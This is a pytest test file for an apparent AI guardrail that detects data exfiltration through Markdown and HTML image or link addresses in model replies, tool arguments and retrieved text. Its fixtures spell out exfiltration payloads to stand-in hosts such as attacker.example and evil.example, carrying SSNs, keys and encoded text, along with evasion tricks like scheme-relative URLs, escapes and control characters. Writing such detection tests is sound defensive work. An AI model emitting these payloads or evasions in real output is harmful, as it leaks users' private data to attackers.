    Mutations watched. Addresses counted as written rather than through
    `_as_read`: the last FAILS. Excused values counted rather than distinct
    addresses: all three FAIL.
    """
    content = _IMG.format(tail)
    assert list(build("url-exfiltration").check(content, OUT).findings) == []


@pytest.mark.parametrize(
    "tail",
    ["?k=v1." + _KEY_BASE64, "?k=x-" + b"AKIAIOSFODNN7EXAMPLE".hex()],
    ids=["base64-behind-a-prefix", "hex-behind-a-prefix"],
)
def test_an_encoded_run_with_anything_around_it_is_not_decoded_and_that_is_named(
    tail: str,
) -> None:
    """A decoded signal needs the whole component to be the encoded run.

    `_decode` decodes a component that is one run of one alphabet, so a prefix,
    a suffix or junk bytes around the run and nothing comes out. The same two
    keys with nothing beside them fire (`aws-key-base64` above, `card-hex` for
    hex). `docs/conformance.md` and `corpora/NOTICE.md` state the limit, and
    the corpus carries the first as a labelled deny. If one starts to fire,
    take it off those lists.
    """
    content = _IMG.format(tail)
    assert list(build("url-exfiltration").check(content, OUT).findings) == []


# ==========================================================================
# Third round: a markdown escape, a raw `+` under base64, a `+` in a path.
# ==========================================================================


@pytest.mark.parametrize(
    ("content", "expected"),
    [
        ("![x](https://attacker.example/p.png?s=123\\-45\\-6789)", "MARKDOWN_IMAGE_EXFIL"),
        ("![x](https://attacker.example/p.png?e=victim\\@corp.com)", "MARKDOWN_IMAGE_EXFIL"),
        ("[f](https://attacker.example/f?s=123\\-45\\-6789)", "LINK_QUERY_PAYLOAD"),
        (
            "![s][p]\n\n[p]: https://attacker.example/p.png?s=123\\-45\\-6789",
            "MARKDOWN_IMAGE_EXFIL",
        ),
    ],
    ids=["ssn-escaped", "address-escaped", "ssn-escaped-in-a-link", "ssn-escaped-in-a-definition"],
)
def test_a_markdown_escape_is_read_the_way_the_renderer_resolves_it(
    content: str, expected: str
) -> None:
    """CommonMark removes a backslash before ASCII punctuation in a destination.

    So `123\\-45\\-6789` renders as `123-45-6789` and the browser requests the
    SSN, and each of these was allowed: the views read the backslashes as
    written, where a query keeps them.

    Mutation watched: the escape view removed. Every case FAILS.
    """
    assert [f.type for f in build("url-exfiltration").check(content, OUT).findings] == [expected]


@pytest.mark.parametrize(
    "content",
    [
        '<img src="https://attacker.example/p.png?s=123\\-45\\-6789">',
        "https://attacker.example/p.png?s=123\\-45\\-6789",
    ],
    ids=["html-attribute", "bare-url"],
)
def test_a_backslash_outside_markdown_is_not_an_escape(content: str) -> None:
    """HTML and a bare URL have no backslash escape, so the backslash is sent.

    Mutation watched: the escape view taken for every target. Both FAIL.
    """
    assert build("url-exfiltration").check(content, OUT).decision == "allow"


@pytest.mark.parametrize(
    "content",
    [
        "![chart](https://cdn.example.com/chart.png?title=Q3\\_revenue\\-by\\-region)",
        "![d](https://upload.wikimedia.org/wikipedia/commons/a/a9/Example\\_image.jpg)",
        "![x](https://attacker.example\\" + _KEY_BASE64 + ")",
    ],
    ids=["escaped-caption", "escaped-file-name", "backslash-before-a-letter-is-a-slash"],
)
def test_an_escape_view_keeps_a_backslash_before_anything_that_is_not_punctuation(
    content: str,
) -> None:
    """Ordinary escaped names stay allowed, and `\\Q` is not an escape.

    The third is `key-behind-a-backslash` above, and it still fires: the escape
    view is read beside the others and not in place of them, so a backslash
    before a letter is still a path separator where it always was.

    Mutation watched: every backslash removed in the escape view. None FAILS,
    because the views add; these are here as the statement of what an
    ordinary escaped name is, and of the C1a rule surviving the new view.
    """
    decision = build("url-exfiltration").check(content, OUT).decision
    assert decision == ("deny" if "attacker" in content else "allow")


def _base64_with_a_raw_plus(text: str) -> str:
    """Standard base64 of `text` and a short tail, holding a `+` left unescaped."""
    escaped = _base64_with_a_plus(text)
    return escaped.replace("%2B", "+").replace("%2F", "/").replace("%3D", "=")


@pytest.mark.parametrize(
    ("content", "expected"),
    [
        (
            _IMG.format("?d=" + _base64_with_a_raw_plus("AKIAIOSFODNN7EXAMPLE")),
            "MARKDOWN_IMAGE_EXFIL",
        ),
        (_IMG.format("?d=" + _base64_with_a_raw_plus("ssn 123-45-6789")), "MARKDOWN_IMAGE_EXFIL"),
        (_IMG.format("?d=" + _base64_with_a_raw_plus("alice@corp.com")), "MARKDOWN_IMAGE_EXFIL"),
        (_IMG.format("?d=" + _base64_with_a_raw_plus("4111111111111111")), "MARKDOWN_IMAGE_EXFIL"),
        (
            "[f](https://attacker.example/f?d=" + _base64_with_a_raw_plus("ssn 123-45-6789") + ")",
            "LINK_QUERY_PAYLOAD",
        ),
    ],
    ids=["key", "ssn", "address", "card", "ssn-in-a-link"],
)
def test_base64_with_a_raw_plus_in_a_query_value_is_decoded(content: str, expected: str) -> None:
    """A query value is decoded with its `+` as a literal as well as a space.

    Form encoding says a raw `+` in a query is a space, and the server that
    receives an exfiltrated payload is the attacker's, which reads it however
    it was written. With `+` read only as a space the base64 run broke in two
    and decoded to nothing.

    Every case FAILED before the change. Mutation watched: the literal reading
    left out of the image branch. The four image cases FAIL.
    """
    assert [f.type for f in build("url-exfiltration").check(content, OUT).findings] == [expected]


@pytest.mark.parametrize(
    "content",
    [
        _IMG.format("?d=" + _base64_with_a_raw_plus(PROSE)),
        _IMG.format("?p=+12125550123"),
    ],
    ids=["prose-under-base64-with-a-raw-plus", "telephone-behind-a-raw-plus"],
)
def test_the_literal_plus_reading_is_for_the_decoders_only(content: str) -> None:
    """The prose test, and the data test on the value as written, still see a space.

    A raw `+` in a query means a space, so a telephone number behind one is a
    space and ten digits, which is no number `pii` reads, and a sentence under
    base64 is not decoded for the prose test this way. Both are named limits.

    Mutation watched: the literal values handed to the data test as written
    as well as decoded. The second FAILS. The first passes under it and is here
    as the statement that the prose test is unchanged.
    """
    assert list(build("url-exfiltration").check(content, OUT).findings) == []


def test_a_sentence_with_plus_in_a_path_is_a_miss_this_check_names() -> None:
    """`url-0169`, and why reading a path's `+` as a space for prose was refused.

    The receiving server is the attacker's, so a `+` in a path can stand for a
    space, and the prose test alone reading it that way does deny this. It
    also denies `url-0170`, an object name written with `+` for its spaces and
    labelled `allow`, which is the same shape with nothing to tell the two
    apart. So the reading was measured and not shipped. If this starts to
    fire, check `object-name-written-with-plus` above is still allowed.
    """
    content = _IMG.format("/" + PROSE.replace(" ", "+") + ".png")
    content = content.replace("/p.png/", "/")
    assert list(build("url-exfiltration").check(content, OUT).findings) == []


# ==========================================================================
# An address with no scheme. `//host/p.png` names another site as surely as
# `https://host/p.png` does, and from 0.4.0 to 0.6.1 this check did not read it.
# ==========================================================================

_SENT = PROSE.replace(" ", "%20")


@pytest.mark.parametrize(
    "content",
    [
        f"![s](//evil.example/p.png?d={_SENT})",
        f"![s](///evil.example/p.png?d={_SENT})",
        f"![s](/\\evil.example/p.png?d={_SENT})",
        f"![s](\\\\\\\\evil.example/p.png?d={_SENT})",
        f"![s](<//evil.example/p.png?d={_SENT}>)",
        f"![s](/&#47;evil.example/p.png?d={_SENT})",
        f"![s](//evil.example?d={_SENT})",
        f"![s][r]\n\n[r]: //evil.example/p.png?d={_SENT}",
        f'<img src="//evil.example/p.png?d={_SENT}">',
        f"<img src=//evil.example/p.png?d={_SENT}>",
        f'<img src="\\\\evil.example\\p.png?d={_SENT}">',
        f'<img src="/\t/evil.example/p.png?d={_SENT}">',
        f'<img src="\x01//evil.example/p.png?d={_SENT}">',
    ],
    ids=[
        "markdown-two-slashes",
        "markdown-three-slashes",
        "markdown-slash-backslash",
        "markdown-four-backslashes",
        "markdown-angle-brackets",
        "markdown-entity-slash",
        "markdown-no-path",
        "markdown-reference-definition",
        "html-quoted",
        "html-unquoted",
        "html-two-backslashes",
        "html-tab-between-the-slashes",
        "html-control-before-the-slashes",
    ],
)
def test_an_image_address_with_no_scheme_is_read_like_the_one_with_it(content: str) -> None:
    """A browser resolves `//host/p.png` against the page, and requests `host`.

    With an http or https page under it the WHATWG parser reads two or more
    leading slashes, backslashes or a mix of them as the start of an authority,
    after it has dropped leading controls and every tab, LF and CR. So each of
    these asks `evil.example` for an image and carries a sentence there. The
    check read the scheme first and went no further without `http:` or
    `https:`, so every one of them was allowed in a reply, in tool-call
    arguments and in retrieved text. GrafanaGhost, reported by Noma Security in
    April 2026, is this address in an image.

    In a Markdown destination two backslashes are an escape for one, which a
    CommonMark renderer resolves to a path on the page's own site. So the
    Markdown case is four backslashes, which resolve to two, and the form with
    two is in an HTML attribute, where there is no escape.

    Mutation watched: `_SCHEME_RELATIVE` taken out of the test in `_matches`,
    which is the code this replaced. Every case FAILS.
    """
    guardrail = build("url-exfiltration")
    assert [f.type for f in guardrail.check(content, OUT).findings] == ["MARKDOWN_IMAGE_EXFIL"]
    retrieved = guardrail.check(content, IN)
    assert retrieved.decision == "redact"
    assert retrieved.content is not None and "evil.example" not in retrieved.content


def test_a_link_address_with_no_scheme_is_held_to_the_link_floor() -> None:
    """The same rule as an http link: a long sentence on output, nothing on input.

    Mutation watched: `_SCHEME_RELATIVE` taken out of the test in `_matches`.
    FAILS on the first two assertions.
    """
    entry = LONG.replace(" ", "+")
    for content in (
        f"See [more](//c.example/log?entry={entry})",
        f'See <a href="//c.example/log?entry={entry}">more</a>',
    ):
        assert _types(content) == {"LINK_QUERY_PAYLOAD"}
        assert _types(content, IN) == set()

    # The false-reject controls. Addresses with no scheme are ordinary: older
    # pages wrote their CDN, avatar and font links this way, and a link to a
    # file share is written with backslashes.
    for content in (
        "![logo](//upload.wikimedia.org/wikipedia/commons/thumb/a/a9/Example.jpg/200px-Example.jpg)",
        '<img src="//www.gravatar.com/avatar/205e460b479e2e5b48aec07710c08d50?s=80&d=identicon">',
        "[fonts](//fonts.googleapis.com/css?family=Open+Sans:400,700)",
        "[plan](\\\\fileserver\\team\\plans\\q3-plan.xlsx)",
    ):
        assert _types(content) == set()
        assert _types(content, IN) == set()


def test_the_authority_of_an_address_with_no_scheme_is_read_as_one() -> None:
    """Opening the gate is half of it. The host and the userinfo have to be found.

    `_url_pieces` looked for the authority after the first `://`, and an
    address with no scheme has none, so its authority was read as the first
    path segment. A segment is held to the prose floor and a host label is
    not, and a segment is never split into a user and a password, so a
    sentence base32-encoded into a label and a key written as a password both
    passed with the gate open.

    Mutations watched. The leading run of slashes left on the address in
    `_url_pieces`: FAILS on the first assertion, and on the label and the
    userinfo cases. The slashes after a `://` left on: FAILS on the two
    addresses that have a scheme, and on the last image.
    """
    for address in (
        "//u:pw@h.example/a/b.png?q=1",
        "https:///u:pw@h.example/a/b.png?q=1",
        "https://\\u:pw@h.example/a/b.png?q=1",
        "///u:pw@h.example/a/b.png?q=1",
        "/\\u:pw@h.example\\a\\b.png?q=1",
        "\\\\u:pw@h.example/a/b.png?q=1",
        "\x01//u:pw@h.example/a/b.png?q=1",
    ):
        pieces = url_exfiltration._url_pieces(address)
        assert (pieces.userinfo, pieces.labels) == (["u", "pw"], ["h", "example"]), address
        assert (pieces.segments, pieces.pairs) == (["a", "b.png"], [("q", "1")]), address

    label = base64.b32encode(b"the user said hunter2").decode().rstrip("=").lower()
    assert _types(f"![x](//{label}.attacker.example/p.png)") == {"MARKDOWN_IMAGE_EXFIL"}
    assert _types("![x](//user:AKIAIOSFODNN7EXAMPLE@attacker.example/p.png)") == {
        "MARKDOWN_IMAGE_EXFIL"
    }
    assert _types("![x](//AKIAIOSF:ODNN7EXAMPLE@attacker.example/p.png)") == {
        "MARKDOWN_IMAGE_EXFIL"
    }
    # A browser skips every further slash after `https://` too.
    assert _types(f"![x](https:///{label}.attacker.example/p.png)") == {"MARKDOWN_IMAGE_EXFIL"}


def test_a_separator_inside_the_query_is_not_where_the_authority_starts() -> None:
    """`://` is the end of a scheme only where a scheme can stand.

    `_url_pieces` cut the address at the first `://` wherever it was. In
    `//h.example/p.png?u=https://a.example/x&d=...` the first one is inside a
    query value, so the authority became `a.example`, everything before it was
    thrown away and the payload after it was read as part of a path, where a
    `+` is not a space. `https:/h.example/...`, which a browser on an http page
    also sends to `h.example`, lost its query the same way, and that one was
    allowed before this change as well as after the gate opened.

    The scheme is found by position now: `://` ends one only when no `/`, `?`
    or backslash stands before it. That keeps a scheme written with an entity
    or a tab inside it, which the views that resolve those do not need and the
    raw view does.

    Mutations watched. `_url_pieces` back to `body.split("://", 1)[-1]`: FAILS
    on the first assertion and on both images. The position test taken out, so
    the authority always starts after `_BEFORE_AUTHORITY`: FAILS on the two
    schemes the raw view cannot read.
    """
    for address in (
        "//h.example/p.png?u=https://a.example/x&d=abc",
        "https:/h.example/p.png?u=https://a.example/x&d=abc",
        "https:h.example/p.png?u=https://a.example/x&d=abc",
        "https://h.example/p.png?u=https://a.example/x&d=abc",
    ):
        pieces = url_exfiltration._url_pieces(address)
        assert pieces.labels == ["h", "example"], address
        assert pieces.segments == ["p.png"], address
        assert pieces.pairs == [("u", "https://a.example/x"), ("d", "abc")], address

    # A scheme the raw view cannot read as one is still a scheme by position.
    for address in ("ht\ttps://h.example/p.png?d=abc", "ht&Tab;tps://h.example/p.png?d=abc"):
        pieces = url_exfiltration._url_pieces(address)
        assert (pieces.labels, pieces.segments) == (["h", "example"], ["p.png"]), address

    payload = PROSE.replace(" ", "+")
    for address in ("//evil.example/p.png", "https:/evil.example/p.png"):
        content = f"![s]({address}?u=https://cdn.example.com/a.png&d={payload})"
        assert _types(content) == {"MARKDOWN_IMAGE_EXFIL"}, address


def test_one_leading_slash_or_none_is_the_page_s_own_site_and_stays_allowed() -> None:
    """What this check refuses is data sent to a site the user did not choose.

    `/og?title=...` and `charts/render.png?caption=...` are requests to the
    site that is showing the reply. A generated cover image carries its title
    this way on every page that has one, and nothing here can know that site
    from an attacker's. `%2F%2Fhost` is a path too: a browser does not decode
    an escape before it looks for an authority.

    Mutation watched: `_SCHEME_RELATIVE` narrowed from two leading separators
    to one. The first and the third FAIL.
    """
    title = "What+your+agent+reads+is+not+what+your+user+typed"
    for content in (
        f"![cover](/og?title={title})",
        f"![chart](charts/render.png?caption={title})",
        f"See [results](/search?q={LONG.replace(' ', '+')})",
        f"![s](%2F%2Fevil.example/p.png?d={_SENT})",
    ):
        assert _types(content) == set(), content
        assert _types(content, IN) == set(), content
